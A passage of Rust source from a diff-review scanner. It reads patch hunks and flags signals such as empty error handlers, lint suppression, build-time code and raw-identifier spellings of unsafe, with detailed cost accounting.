        let next = match order {
            std::cmp::Ordering::Less => a.next().copied(),
            std::cmp::Ordering::Greater => b.next().copied(),
            std::cmp::Ordering::Equal => a.next().zip(b.next()).map(|(x, y)| Hit {
                basis: x.basis.max(y.basis),
                likely: match (x.from_code, y.from_code) {
                    (true, _) => x.likely,
                    (false, true) => y.likely,
                    (false, false) => x.likely && y.likely,
                },
                from_code: x.from_code || y.from_code,
                released: x.released || y.released,
                read_now: x.read_now || y.read_now,
                forms: x.forms | y.forms,
                spelled_only: x.spelled_only && y.spelled_only,
                ..*x
            }),
        };
        united.extend(next);
    }
}

/// The code of the next line on `side` after line `at` of the text `lines`, in the reading
/// `views`: the line that follows it in that version of the file, when the text holds it.
fn next_line_on<'a>(
    lines: &[&'a PatchLine],
    views: &'a [(Option<String>, Option<String>)],
    side: Side,
    at: usize,
) -> Option<&'a str> {
    let other = match side {
        Side::New => PatchLineKind::Removed,
        Side::Old => PatchLineKind::Added,
    };
    let next = at + 1 + lines[at + 1..].iter().position(|l| l.kind != other)?;
    let view = match side {
        Side::New => views[next].1.as_deref(),
        Side::Old => views[next].0.as_deref(),
    };
    Some(view.unwrap_or(lines[next].text.as_str()))
}

/// What every rule finds in one reading of the text `lines` (`from_code`: the first, which
/// starts every side in code), on the changed lines of the sides the reading covers, in line
/// order and then the order of [`EvidenceSignal::ALL`]. Block comments and strings are followed
/// through the text on each side as the reading follows them. In a Rust text the integrity
/// signals come from the tokens of each side ([`rust_tokens::read_hunk`]), merged in line by
/// line: the reader gives them in line order, so nothing is sorted or searched here (a text
/// can hold a million of them).
fn view_matches(
    lines: &[&PatchLine],
    language: Option<Language>,
    rules: &[&Rule],
    reading: &Views,
    from_code: bool,
) -> Vec<Hit> {
    let views = &reading.lines;
    let next_on = |side: Side, at: usize| next_line_on(lines, views, side, at);
    let tokens = if language == Some(Language::Rust) {
        rust_reader_items(lines, reading)
    } else {
        rust_tokens::HunkItems::default()
    };
    // How far into each side's token items the lines have come.
    let (mut new_read, mut old_read) = (0usize, 0usize);
    let mut found: Vec<Hit> = Vec::new();
    for (at, line) in lines.iter().enumerate() {
        let (side, covered, number, view, read, read_to) = match line.kind {
            PatchLineKind::Context => continue,
            PatchLineKind::Added => (
                Side::New,
                reading.new,
                line.new_line,
                views[at].1.as_deref(),
                &tokens.new,
                &mut new_read,
            ),
            PatchLineKind::Removed => (
                Side::Old,
                reading.old,
                line.old_line,
                views[at].0.as_deref(),
                &tokens.old,
                &mut old_read,
            ),
        };
        if !covered {
            continue;
        }
        // A further reading of a text repeats nothing the first one did. The rules that read
        // the raw line gave their answer there, and a line that is blank in this reading
        // (as most are in the reading from inside a comment, to its first `*/`) holds no
        // token for a rule or for the reader. So a further reading costs little beyond the
        // scan itself, where it shows nothing. (No test can hold these two skips: without
        // them the answers are the same and only the cost is not.)
        if !from_code && view.is_some_and(|code| code.trim().is_empty()) {
            continue;
        }
        let Some(number) = number else { continue };
        let raw = if from_code && language == Some(Language::Rust) {
            without_raw_prefixes(&line.text)
        } else {
            None
        };
        let raw = raw.as_deref().unwrap_or(line.text.as_str());
        let spelled = second_reading(language, view, raw);
        let second = (language, spelled.as_ref());
        let hits = |rule: &Rule| {
            let text = match rule.view {
                View::Raw => raw,
                // A rule that reads code needs a language; `Scope::Any` code rules have none.
                View::Code => view.unwrap_or(line.text.as_str()),
            };
            match rule.matches {
                Match::Tokens(tokens) => tokens_hit(rule, text, tokens),
                Match::AnyCode => !text.trim().is_empty(),
                Match::Secret => looks_like_secret(text),
                Match::Imports(modules) => imports_module(text, &line.text, modules),
                Match::EmptyHandler => {
                    language.is_some_and(|l| empty_handler(l, text, next_on(side, at)))
                }
                Match::Spaced { heads, tails } => spaced(text, heads, tails),
                Match::LintOff => lint_off(text),
                Match::Builds => builds(text),
            }
        };
        for signal in EvidenceSignal::ALL {
            let (mut basis, mut spelled_only) =
                line_basis(rules, (signal, side), from_code, &hits, second);
            let mut likely = false;
            let mut forms = u8::from(basis.is_some()) * rust_tokens::BY_CALL;
            // The reader's items are in the order this loop goes in: by line, then by signal.
            while read
                .get(*read_to)
                .is_some_and(|item| (item.line, item.signal) < (at, signal))
            {
                *read_to += 1;
            }
            if let Some(item) = read.get(*read_to)
                && (item.line, item.signal) == (at, signal)
            {
                basis = basis.max(Some(item.basis));
                likely = item.test_likely && side == Side::New;
                forms |= item.forms;
                spelled_only = false;
            }
            if let Some(basis) = basis {
                found.push(Hit {
                    at,
                    side,
                    signal,
                    number,
                    basis,
                    likely,
                    from_code,
                    released: false,
                    read_now: true,
                    forms,
                    spelled_only,
                });
            }
        }
    }
    found
}

/// The second reading of the code view `view` of a line whose raw text is `raw`, in a file of
/// `language` ([`crate::spelled`], KI-394): Python's NFKC spellings of names, JavaScript's
/// escapes in names; `None` in any other language, and where the view holds no such spelling.
/// It adds to what the rules find on the line and never takes anything away ([`line_basis`]).
fn second_reading(
    language: Option<Language>,
    view: Option<&str>,
    raw: &str,
) -> Option<crate::spelled::Spelled> {
    match (language, view) {
        (Some(Language::Python), Some(code)) => crate::spelled::python(code),
        (Some(Language::JavaScript), Some(code)) => crate::spelled::javascript(code, raw),
        _ => None,
    }
}

/// What the rules `rules` of `signal` on `side` find on one line of a reading ([`view_matches`]):
/// the highest basis among the rules `hits` says match (only those that read code, in a further
/// reading), or, where none does, among the rules the line's second reading `spelled` matches
/// in a file of `language` ([`spelled_hit`], KI-394); and whether only the second reading did.
fn line_basis(
    rules: &[&Rule],
    (signal, side): (EvidenceSignal, Side),
    from_code: bool,
    hits: &dyn Fn(&Rule) -> bool,
    (language, spelled): (Option<Language>, Option<&crate::spelled::Spelled>),
) -> (Option<Basis>, bool) {
    let of = |r: &&&Rule| r.signal == signal && r.side == side;
    let plain = rules
        .iter()
        .filter(of)
        .filter(|r| from_code || matches!(r.view, View::Code))
        .filter(|r| hits(r))
        .map(|r| r.matches.basis())
        .max();
    if plain.is_some() {
        return (plain, false);
    }
    let (Some(language), Some(spelled)) = (language, spelled) else {
        return (None, false);
    };
    let second = rules
        .iter()
        .filter(of)
        .filter(|r| spelled_hit(r, language, spelled))
        .map(|r| r.matches.basis())
        .max();
    (second, second.is_some())
}

/// `text` with the prefix of each raw identifier blanked (`x.r#unwrap()` reads `x.  unwrap()`),
/// or `None` when it holds none. To the compiler `r#unwrap` is the identifier `unwrap`, so a
/// rule that reads a name has to read it the same way; the rules pass over whitespace, and the
/// columns stay where they were (review V3 round 8, VD3R8-M-1: `x.r#unwrap()` and
/// `X::r#unwrap(x)` left no item). The opener of a raw string (`r#"`) is not an identifier and
/// is left alone.
///
/// The `r` starts a name unless what stands before it belongs to one: an ASCII letter, digit or
/// `_`, or a character past ASCII that is not white space. The compiler has five white space
/// characters past ASCII (U+200E and its kin, [`rust_white`]), and after one of them
/// `r#unwrap` is the name as after a blank (fifth independent review, IR5-M-2: taken for part
/// of a name, the mark left `x.<U+200E>r#unwrap()` and `#[<U+200E>r#ignore]` unread). A
/// byte-order mark (U+FEFF) that begins the line is no part of a name either, on any line (KI-383:
/// `r#unsafe!();` after it raised `unsafe_added` in every release from 0.8.3 to 0.11.2). rustc
/// skips a BOM at the beginning of the source file; treating one at the beginning of later lines
/// is this lexical policy, not compiler equivalence (the lexer view's shebang rule skips it on
/// line 1 too). The equality requires the BOM to be the complete prefix before `r#`; a BOM after
/// whitespace or other text, two BOMs, and a mid-line BOM do not activate this clause (taken for
/// part of a name, as before).
fn without_raw_prefixes(text: &str) -> Option<String> {
    let mut out: Option<Vec<u8>> = None;
    each_raw_prefix(text, |at, name| {
        out.get_or_insert_with(|| text.as_bytes().to_vec())[at..at + name].fill(b' ');
    });
    // Only ASCII bytes (two or eight) were replaced by ASCII blanks: still UTF-8.
    out.and_then(|bytes| String::from_utf8(bytes).ok())
}

/// Each raw identifier of `text`, in order, as the byte it starts at and how many of its bytes
/// [`without_raw_prefixes`] blanks: eight for the name `unsafe` (OD-E), two (its `r#`) for any
/// other.
fn each_raw_prefix(text: &str, mut found: impl FnMut(usize, usize)) {
    let bytes = text.as_bytes();
    let in_name = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || !b.is_ascii();
    // Whether `before` ends in a white space character past ASCII (they are 2 or 3 bytes).
    let after_white = |before: &[u8]| {
        (2..=3).any(|n| before.len() >= n && rust_white(&before[before.len() - n..]) == n)
    };
    for (at, _) in text.match_indices("r#") {
        let starts = at == 0
            || !in_name(bytes[at - 1])
            || after_white(&bytes[..at])
            || &bytes[..at] == "\u{feff}".as_bytes();
        let names = bytes
            .get(at + 2)
            .is_some_and(|b| b.is_ascii_alphabetic() || *b == b'_' || !b.is_ascii());
        if starts && names {
            // `r#unsafe` is the identifier `unsafe`, never the keyword: blanked whole (a listed
            // floor exception, [`tokens_hit`]). A name that goes on (`r#unsafe_x`,
            // `r#unsafeunsafe`, `r#unsafereqwest`, `r#unsafeé`) is another name, and only its
            // `r#` is blanked, as of any other: blanked whole, its rest stood alone and read as
            // a word (KI-360: `r#unsafeunsafe` was unsafe code, `r#unsafereqwest::x` a fetch).
            // What goes on a name is the one definition the Rust token rules read
            // (`continues_rust_name`, KI-368): an ASCII letter, digit or `_`, or a character
            // of `XID_Continue` past ASCII (`r#unsafeé` is the name `unsafeé`, which raises no
            // `unsafe_added`: the token rules read `unsafeé` as one name). The compiler's white
            // space past ASCII (U+200E) and every other character outside `XID_Continue` end the
            // name `unsafe`, and the eight stay blanked.
            let unsafe_name = text[at + 2..].starts_with("unsafe") && !rust_name_at(text, at + 8);
            found(at, if unsafe_name { 8 } else { 2 });
        }
    }
}

/// The reader of tokens' items of a Rust reading (first read from its views, where OD-E blanked
/// the name `r#unsafe` whole), with what a second reading adds (KI-369): the same views with the
/// name `unsafe` written back where OD-E blanked it in code ([`Views::raw_unsafe`]), so that
/// `#[cfg(r#unsafe)]` is a predicate and `r#unsafe` compared with itself a trivial assertion, as
/// `r#foo` is. The second reading only adds: an item of the first stays exactly as it is, and an
/// item it does not have is taken from the second. So the name, now one of the reader's tokens,
/// takes no place a bounded construct of the first reading needed (Vesper, round 1 of lane UNI:
/// `x.unwrap::<(r#unsafe, A, …)>()` with thirty `A` keeps its `panic_path_added`). Only a
/// reading that blanked such a name is read twice, and the copy of its views is counted while
/// it is alive.
fn rust_reader_items(lines: &[&PatchLine], reading: &Views) -> rust_tokens::HunkItems {
    let old = rust_tokens::read_hunk(lines, &reading.lines, reading.old, reading.new);
    if reading.raw_unsafe.is_empty() {
        return old;
    }
    let _held = Held::of(reading.lines.len());
    let mut named = reading.lines.clone();
    for &(at, new_side, column) in &reading.raw_unsafe {
        let view = if new_side {
            &mut named[at].1
        } else {
            &mut named[at].0
        };
        if let Some(view) = view.as_mut()
            && view.get(column..column + 8) == Some("        ")
        {
            view.replace_range(column + 2..column + 8, "unsafe");
        }
    }
    let added = rust_tokens::read_hunk(lines, &named, reading.old, reading.new);
    drop(named);
    rust_tokens::HunkItems {
        new: added_items(old.new, &added.new),
        old: added_items(old.old, &added.old),
    }
}

/// `first` (items in line order, then signal order) with each item of `second` it has no item
/// for at that line and signal, in that order.
fn added_items(
    first: Vec<rust_tokens::Item>,
    second: &[rust_tokens::Item],
) -> Vec<rust_tokens::Item> {
    let key = |item: &rust_tokens::Item| (item.line, item.signal);
    let mut out = Vec::with_capacity(first.len() + second.len());
    let mut second = second.iter().peekable();
    for item in first {
        while let Some(extra) = second.next_if(|extra| key(extra) < key(&item)) {
            out.push(*extra);
        }
        second.next_if(|extra| key(extra) == key(&item));
        out.push(item);
    }
    out.extend(second.copied());
    out
}

/// Whether `line`, a line of a Cargo file, switches a lint off (F2b): a key whose value is the
/// string `allow` (`dead_code = "allow"`, `'allow'`, the `level` of an inline table in a
/// `[lints]` table), or a string of flags for the compiler (one that starts with `-`, as in
/// `rustflags`) holding `-A` or `-A<lint>`, `--allow` or `--allow=<lint>`, `--cap-lints=allow`,
/// or `--cap-lints` followed by `allow`, also in the next string of the line.
fn lint_off(line: &str) -> bool {
    let mut cap = false;
    toml_strings(line, |held, value| {
        if value && held == "allow" {
            return true;
        }
        let flags = held.trim_start().starts_with('-');
        held.split_ascii_whitespace().any(|arg| {
            let off = (cap && arg == "allow")
                || (flags
                    && (arg.starts_with("-A")
                        || arg == "--allow"
                        || arg.starts_with("--allow=")
                        || arg == "--cap-lints=allow"));
            cap = flags && arg == "--cap-lints";
            off
        })
    })
}

/// Whether `line`, a line of Cargo's manifest, declares code that runs at build time (F2b): a
/// build script (`build = "…"`, `build = true`) or a procedural macro (`proc-macro = true`,
/// `proc_macro = true`), as a key of its own or the last part of a dotted key.
fn builds(line: &str) -> bool {
    let Some((key, value)) = line.split_once('=') else {
        return false;
    };
    let key = key.trim().trim_matches(['"', '\'']);
    let value = value.trim_start();
    match key.rsplit('.').next() {
        Some("build") => value.starts_with(['"', '\'']) || value.starts_with("true"),
        Some("proc-macro" | "proc_macro") => value.starts_with("true"),
        _ => false,
    }
}

/// Whether `text` holds one of `heads`, whole and with no [`is_boundary_blocker`] byte before
/// it, followed by one of `tails` ([`follows`]): `# [allow(` holds `#` and `[allow(`.
fn spaced(text: &str, heads: &[&str], tails: &[&str]) -> bool {
    let bytes = text.as_bytes();
    heads.iter().any(|head| {
        text.match_indices(head).any(|(start, _)| {
            (start == 0 || !is_boundary_blocker(bytes[start - 1]))
                && tails
                    .iter()
                    .any(|tail| follows(&bytes[start + head.len()..], tail.as_bytes()).is_some())
        })
    })
}

/// Where `tail` ends in `rest`, when `rest` begins with it and the whitespace before each of
/// the tail's bytes is passed over.
fn follows(rest: &[u8], tail: &[u8]) -> Option<usize> {
    let mut at = 0;
    for expected in tail {
        while rest.get(at).is_some_and(u8::is_ascii_whitespace) {
            at += 1;
        }
        if rest.get(at) != Some(expected) {
            return None;
        }
        at += 1;
    }
    Some(at)
}

/// Whether `code` (a line's code view) opens an error handler that does nothing, given the code
/// of the line after it on the same side (`None` when the hunk ends there).
///
/// - Python: `except …:` whose body is `pass` or `...`, on the same line or the next.
/// - JS and TS: `catch`, with or without a binding, whose block is empty: `{}` on the line, `{`
///   ending the line and `}` starting the next, or the whole empty block on the next line. Also
///   a promise's `.catch(…)` whose handler is a function with an empty body, on one line.
/// - Go: `if err != nil {`, with or without a statement before the test, closed at once, on the
///   line or the next.
///
/// A handler whose body the hunk does not show is not evidence: the next line must be there.
fn empty_handler(language: Language, code: &str, next: Option<&str>) -> bool {
    let line = code.trim();
    let next = next.map(str::trim);
    let nothing = |body: &str| matches!(body, "pass" | "...");
    // The block after `head` is empty: `{}` here, or `{` here and `}` first on the next line.
    let empty_block = |after: &str| {
        let after = after.trim();
        let closed_here = after
            .strip_prefix('{')
            .is_some_and(|rest| rest.trim_start().starts_with('}'));
        let block_on_next_line = after.is_empty()
            && next.is_some_and(|n| {
                n.strip_prefix('{')
                    .is_some_and(|rest| rest.trim_start().starts_with('}'))
            });
        closed_here
            || (after == "{" && next.is_some_and(|n| n.starts_with('}')))
            || block_on_next_line
    };
    match language {
        Language::Python => {
            let Some(rest) = line.strip_prefix("except") else {
                return false;
            };
            if rest.as_bytes().first().is_some_and(|b| is_ident(*b)) {
                return false;
            }
            let Some((_, body)) = rest.rsplit_once(':') else {
                return false;
            };
            let body = body.trim();
            nothing(body) || (body.is_empty() && next.is_some_and(nothing))
        }
        Language::JavaScript => {
            // Each `catch` reads on from where it stands, and the text after one `)` or one
            // `(…)` may be read for many of them (`catch(catch(catch(…`, `.catch((.catch((…`),
            // so what is found after a closer is found once for the line: the closer of each
            // `(` in one pass ([`Parens`]), the next `)` from a place that only moves on, and
            // the block after a binding's `)` once for that `)`. Each was a walk to the end of
            // the line for every `catch` (2 MB of `x.catch((` took 254 s; 2026-11-18).
            let parens = Parens::of(line);
            let (mut next_close, mut block_after) = (NextClose::of(line), None);
            line.match_indices("catch").any(|(at, word)| {
                // A promise's `.catch(…)` swallows when its handler is a function with an
                // empty body.
                if at > 0 && line.as_bytes()[at - 1] == b'.' {
                    return empty_callback(&line[at + word.len()..], &parens);
                }
                let before_ok = at == 0 || !is_boundary_blocker(line.as_bytes()[at - 1]);
                let after = line[at + word.len()..].trim_start();
                if !before_ok || after.as_bytes().first().is_some_and(|b| is_ident(*b)) {
                    return false;
                }
                // An optional binding in parentheses, then the block.
                let Some(binding) = after.strip_prefix('(') else {
                    return empty_block(after);
                };
                let Some(close) = next_close.from(line.len() - binding.len()) else {
                    return false;
                };
                match block_after {
                    Some((seen, empty)) if seen == close => empty,
                    _ => {
                        let empty = empty_block(&line[close + 1..]);
                        block_after = Some((close, empty));
                        empty
                    }
                }
            })
        }
        // `if err != nil {` and `if err := f(); err != nil {`: the test comes last in the head.
        Language::Go => line.strip_prefix("if ").is_some_and(|head| {
            head.rsplit_once("err != nil")
                .is_some_and(|(_, after)| empty_block(after))
        }),
        Language::Rust | Language::Shell | Language::Yaml => false,
    }
}

/// Whether `after` (what follows `.catch` on a line of code) is a call whose argument is a
/// function with an empty body: `(() => {})`, `(e => {})`, `(async (e) => { })`,
/// `(function () {})`. Anything else, including a handler that names a function, is not.
fn empty_callback<'a>(after: &'a str, parens: &Parens<'a>) -> bool {
    let Some(inner) = after.trim_start().strip_prefix('(') else {
        return false;
    };
    let inner = inner.trim_start();
    let inner = inner.strip_prefix("async ").unwrap_or(inner).trim_start();
    let body = if let Some(rest) = inner.strip_prefix("function") {
        // An optional name, then the parameters.
        let rest = rest.trim_start();
        let name = rest.bytes().take_while(|b| is_ident(*b)).count();
        let Some(rest) = rest
            .get(name..)
            .and_then(|rest| parens.after(rest.trim_start()))
        else {
            return false;
        };
        rest
    } else {
        let after_parameters = if inner.starts_with('(') {
            parens.after(inner)
        } else {
            inner.get(inner.bytes().take_while(|b| is_ident(*b)).count()..)
        };
        let Some(rest) = after_parameters.and_then(|rest| rest.trim_start().strip_prefix("=>"))
        else {
            return false;
        };
        rest
    };
    body.trim_start()
        .strip_prefix('{')
        .and_then(|rest| rest.trim_start().strip_prefix('}'))
        .is_some_and(|rest| rest.trim_start().starts_with(')'))
}

/// The `(` of a line of code paired with the `)` that closes it, nesting counted, found in one
/// pass the first time they are asked for. [`Parens::after`] answers for any suffix of the
/// line.
struct Parens<'a> {
    line: &'a str,
    pairs: std::cell::OnceCell<Vec<(usize, usize)>>,
}

impl<'a> Parens<'a> {
    fn of(line: &'a str) -> Self {
        Self {
            line,
            pairs: std::cell::OnceCell::new(),
        }
    }

    /// What follows the `)` that matches the `(` that `text` (a suffix of the line) starts
    /// with: for `(a = f(), b) => {}`, ` => {}`. `None` when `text` does not start with `(` or
    /// it is never closed. The line is a code view, so a parenthesis in a string is blank.
    /// Before, the first `)` ended the parameters, and a default value that calls a function
    /// hid an empty handler (review V3 round 2, VD3R2-L-1); until 2026-11-18 each call walked
    /// from its `(` to the closer.
    fn after(&self, text: &'a str) -> Option<&'a str> {
        if text.as_bytes().first() != Some(&b'(') {
            return None;
        }
        let open = self.line.len() - text.len();
        debug_assert!(std::ptr::eq(text.as_ptr(), self.line[open..].as_ptr()));
        let pairs = self.pairs.get_or_init(|| {
            let (mut pairs, mut opened) = (Vec::new(), Vec::new());
            for (at, byte) in self.line.bytes().enumerate() {
                match byte {
                    b'(' => opened.push(at),
                    b')' => pairs.extend(opened.pop().map(|open| (open, at))),
                    _ => {}
                }
            }
            pairs.sort_unstable();
            pairs
        });
        let at = pairs.binary_search_by_key(&open, |pair| pair.0).ok()?;
        self.line.get(pairs[at].1 + 1..)
    }
}

/// The first `)` of a line at or after a place, for places that do not move back: each byte
/// is looked at once however many places ask.
struct NextClose<'a> {
    line: &'a [u8],
    /// The last place asked from, and the answer.
    last: Option<(usize, Option<usize>)>,
}

impl<'a> NextClose<'a> {
    fn of(line: &'a str) -> Self {
        Self {
            line: line.as_bytes(),
            last: None,
        }
    }

    fn from(&mut self, place: usize) -> Option<usize> {
        if let Some((asked, found)) = self.last
            && place >= asked
            && found.is_none_or(|close| close >= place)
        {
            return found;
        }
        let found = self.line[place..]
            .iter()
            .position(|byte| *byte == b')')
            .map(|at| place + at);
        self.last = Some((place, found));
        found
    }
}

/// The distinct signals of `found`, in [`EvidenceSignal::ALL`] order.
fn distinct(found: &[(Side, EvidenceSignal, u32)]) -> Vec<EvidenceSignal> {
    EvidenceSignal::ALL
        .into_iter()
        .filter(|signal| found.iter().any(|(_, s, _)| s == signal))
        .collect()
}

/// What reading has cost, counted and not timed: how many times lines were scanned (a view of
/// a line is made by one scan of it or by several, one for each reading the view unites), how
/// many times a rule was asked of a line or of a view, and how many of the views made here
/// were alive at once at the most; and the bytes of lines the reading carried from hunk to
/// hunk read.
#[derive(Debug, Default)]
struct Work {
    scans: Cell<usize>,
    rules: Cell<usize>,
    alive: Cell<usize>,
    most: Cell<usize>,
    carried: Cell<usize>,
}

thread_local! {
    /// The bytes of lines the reading carried from hunk to hunk has read on this thread, each
    /// line counted with its end ([`carried_bytes_on_this_thread`]).
    static CARRIED_ON_THREAD: Cell<usize> = const { Cell::new(0) };
}

/// Not part of the API, and may change: the bytes of lines the reading carried from hunk to
/// hunk has read on this thread since it started, each line counted with its end, by every
/// reader. The tests that hold what one request reads, whatever readers it makes, take the
/// difference before and after it.
#[doc(hidden)]
#[must_use]
pub fn carried_bytes_on_this_thread() -> usize {
    CARRIED_ON_THREAD.with(Cell::get)
}

impl Work {
    /// The view of `line` in the reading carried from hunk to hunk, from `state`, counted.
    fn carried_view(&self, language: Language, line: &str, state: &mut Carried) -> Live<'_> {
        let bytes = line.len() + 1;
        self.carried.set(self.carried.get() + bytes);
        CARRIED_ON_THREAD.with(|read| read.set(read.get() + bytes));
        self.view(carried_view(language, line, state))
    }

    /// Counts a view of a line just made, by `scans` scans of the line, until it is dropped.
    fn view(&self, (text, scans): (String, usize)) -> Live<'_> {
        self.scans.set(self.scans.get() + scans);
        self.alive.set(self.alive.get() + 1);
        self.most.set(self.most.get().max(self.alive.get()));
        Live { text, work: self }
    }
}

/// A view of a line, alive.
struct Live<'w> {
    text: String,
    work: &'w Work,
}

impl Drop for Live<'_> {
    fn drop(&mut self) {
        self.work.alive.set(self.work.alive.get() - 1);
    }
}

/// Which readings of a line a scan asks: all of them, everywhere but in the tests that ask
/// what one reading alone finds.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Asked {
    All,
    /// The reading every release up to 0.8.3 had, alone.
    #[cfg(test)]
    Released,
    /// The lexer reading alone (for a language that has none, its one reading).
    #[cfg(test)]
    Lexer,
}

/// The signals of a file's hunks, asked one hunk at a time.
///
/// Every hunk is read alone, as every release up to 0.8.3 read it. The hunks of a section
/// that creates a file are also read as one text, in the order of the patch: such a hunk is
/// read once more from what the hunks before it left open, one state, when that is something
/// (a block comment or a string). That is the only reading that goes from one hunk to
/// another; the hunks of a file that exists are read each on its own, whatever their numbers
/// say.
///
/// The hunks read together are bounded for the whole patch ([`CarriedShares`]): the created
/// files share 256 KiB of the new side (each line counted with its end) in patch order, and
/// none of the lines read together is longer than 512 bytes. A creation is read together from
/// its first hunk up to the hunk that would take it past what the files before it left, or
/// that has a longer line; from that hunk on, each hunk is read alone, as in 0.8.3. Where that
/// is depends on the patch alone, so every hunk has the same labels however the hunks are
/// asked for, and one request reads at most 256 KiB in the carried reading, whatever it asks.
/// [`Self::new`] and [`Self::naming`] read the file as the only file of its patch; the views
/// of a patch read it with its share ([`Self::in_patch`]).
///
/// What it costs, for any patch. For each side a line is on, one view of it is made as 0.8.3
/// made it, and for Rust one more as the compiler's lexer reads it; on its new side one more
/// when it stands in a later hunk of a creation, read together, that came into something
/// open. A view is
/// made by scanning the line once for each reading it unites: at most eight times for the
/// view of 0.8.3 (as in 0.8.3), five for the lexer's, and five (Rust) or eight for the
/// carried one; for ordinary text once each. A view leaves the state the next hunk goes on
/// from, so no line is read only to pass a state on. The rules of a signal are asked in
/// their order until one finds something, as in 0.8.3. Of the views made here one is alive
/// at a time (the view of 0.8.3 keeps one string for each of its scans while it unites
/// them, as it always did). What is kept:
///
/// - For hunks asked for in file order ([`Self::new`], or [`Self::in_patch`] naming none: the
///   rank's reading of each file, with its share, and a listing by path), one state, however
///   many hunks the file has. The outline and the listing of every hunk make no reader of
///   their own: they take the labels from the rank's reading.
/// - For hunks asked for in any other order, which are named first ([`Self::naming`], or
///   [`Self::in_patch`] naming them: a listing by address), the labels of the named hunks of
///   a creation, eight bytes each. The file is gone through once, as far as the last hunk
///   named; a hunk on the way that was not named is scanned once, for the state alone.
/// - A hunk of a creation behind the place the reading has come to, that was not named, is
///   answered by going through the file again from its top, as far as that hunk and never
///   past the file's share above (no view of a patch asks for one).
pub struct HunkLabels<'a> {
    file: &'a ReviewFile,
    kind: FileKind,
    rules: Vec<&'static Rule>,
    /// The file is one the patch creates, in a language, and more than one of its hunks are
    /// read together: those hunks are also one text.
    one_text: Option<Language>,
    /// How many of the file's hunks, from the first, are read together: its share of the
    /// patch's carried reading ([`CarriedShares`]).
    together: usize,
    /// The hunks named to be asked for in any order, ascending.
    named: Vec<u32>,
    /// The named hunks the reading has come to, ascending, each with its labels as bits in
    /// [`EvidenceSignal::ALL`] order.
    labels: Vec<(u32, u16)>,
    /// Where the reading of a creation stands: the first hunk not come to, and what the
    /// hunks before it left open.
    at: Option<(usize, Carried)>,
    work: Work,
}

impl<'a> HunkLabels<'a> {
    /// A reader for hunks asked for in file order, of `file` read as the only file of its
    /// patch.
    #[must_use]
    pub fn new(file: &'a ReviewFile) -> Self {
        Self::sharing(file, Share::Own)
    }

    /// A reader for the hunks `asked`, given in the order they will be asked for, of `file`
    /// read as the only file of its patch. In file order this is [`Self::new`]; in any other
    /// order the labels of these hunks are kept as the file is gone through, so each is
    /// answered without going through it again.
    #[must_use]
    pub fn naming(file: &'a ReviewFile, asked: &[usize]) -> Self {
        Self::new(file).name(asked)
    }

    /// Not part of the API, and may change: a reader for the hunks `asked` (none: in file
    /// order), as [`Self::naming`], of `file` read with its share of its patch's carried
    /// reading: `file` is the file at `index` of the files `shares` was made from. Every view
    /// of a patch reads its files so.
    #[doc(hidden)]
    #[must_use]
    pub fn in_patch(
        file: &'a ReviewFile,
        shares: &CarriedShares,
        index: usize,
        asked: &[usize],
    ) -> Self {
        Self::sharing(file, shares.share(index)).name(asked)
    }

    fn sharing(file: &'a ReviewFile, share: Share) -> Self {
        let kind = FileKind::of(file);
        let rules = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .collect();
        Self::with(file, kind, rules, share)
    }

    /// Names the hunks `asked`, when they are not in file order.
    fn name(mut self, asked: &[usize]) -> Self {
        if self.one_text.is_some() && !asked.is_sorted_by(|a, b| a < b) {
            // A hunk past the file's share is read alone and needs nothing kept.
            self.named = asked
                .iter()
                .filter(|&&index| index < self.together)
                .filter_map(|&index| u32::try_from(index).ok())
                .collect();
            self.named.sort_unstable();
            self.named.dedup();
        }
        self
    }

    fn with(file: &'a ReviewFile, kind: FileKind, rules: Vec<&'static Rule>, share: Share) -> Self {
        let language = one_text_language(file, &kind, !rules.is_empty());
        let together = match share {
            _ if language.is_none() => 0,
            Share::Own => read_together(&file.patch_twin.hunks, CARRIED_BYTES).0,
            Share::Of(together, _) => together.min(file.patch_twin.hunks.len()),
        };
        Self {
            file,
            // A creation with fewer than two hunks in its share has nothing carried.
            one_text: language.filter(|_| together > 1),
            together,
            kind,
            rules,
            named: Vec::new(),
            labels: Vec::new(),
            at: None,
            work: Work::default(),
        }
    }

    /// The distinct signals in hunk `index` of the file, in [`EvidenceSignal::ALL`] order.
    #[must_use]
    pub fn of(&mut self, index: usize) -> Vec<EvidenceSignal> {
        if let Some(bits) = self.kept_labels(index) {
            return EvidenceSignal::ALL
                .into_iter()
                .enumerate()
                .filter(|(bit, _)| bits & (1 << bit) != 0)
                .map(|(_, signal)| signal)
                .collect();
        }
        let found: Vec<_> = self
            .matches(index)
            .into_iter()
            .map(|(side, signal, line, _)| (side, signal, line))
            .collect();
        distinct(&found)
    }

    /// Not part of the API, and may change: how many times lines were scanned so far, inside
    /// the views made of them (a view unites one scan of its line for each reading it holds).
    /// The tests that hold what a request costs count with it.
    #[doc(hidden)]
    #[must_use]
    pub fn scans(&self) -> usize {
        self.work.scans.get()
    }

    /// Not part of the API, and may change: how many times a rule was asked of a line or of
    /// a view of one so far.
    #[doc(hidden)]
    #[must_use]
    pub fn rule_evaluations(&self) -> usize {
        self.work.rules.get()
    }

    /// Not part of the API, and may change: the most views of lines made by this reader that
    /// were alive at once so far (not the views the released scanner keeps inside its own
    /// view while it unites them). The tests that hold what a scan keeps count with it.
    #[doc(hidden)]
    #[must_use]
    pub fn views_alive_at_most(&self) -> usize {
        self.work.most.get()
    }

    /// Not part of the API, and may change: how many entries are kept now, the labels of
    /// named hunks and the one state of the reading in file order while it is under way.
    #[doc(hidden)]
    #[must_use]
    pub fn entries_kept(&self) -> usize {
        self.labels.len() + usize::from(self.at.is_some())
    }

    /// Not part of the API, and may change: the bytes of lines the reading carried from hunk
    /// to hunk read so far, each line counted with its end. The tests that hold its bound count
    /// with it.
    #[doc(hidden)]
    #[must_use]
    pub fn carried_bytes(&self) -> usize {
        self.work.carried.get()
    }

    /// Not part of the API, and may change: how many of the file's hunks, from the first, are
    /// read together as one text (none for a file that is not such a creation).
    #[doc(hidden)]
    #[must_use]
    pub fn read_together(&self) -> usize {
        if self.one_text.is_some() {
            self.together
        } else {
            0
        }
    }

    /// The labels kept for hunk `index`, when it is a named hunk the reading has come to.
    fn kept_labels(&self, index: usize) -> Option<u16> {
        let index = u32::try_from(index).ok()?;
        let at = self.labels.binary_search_by_key(&index, |&(hunk, _)| hunk);
        at.ok().map(|at| self.labels[at].1)
    }

    /// Whether hunk `index` is one of the hunks named to be asked for in any order.
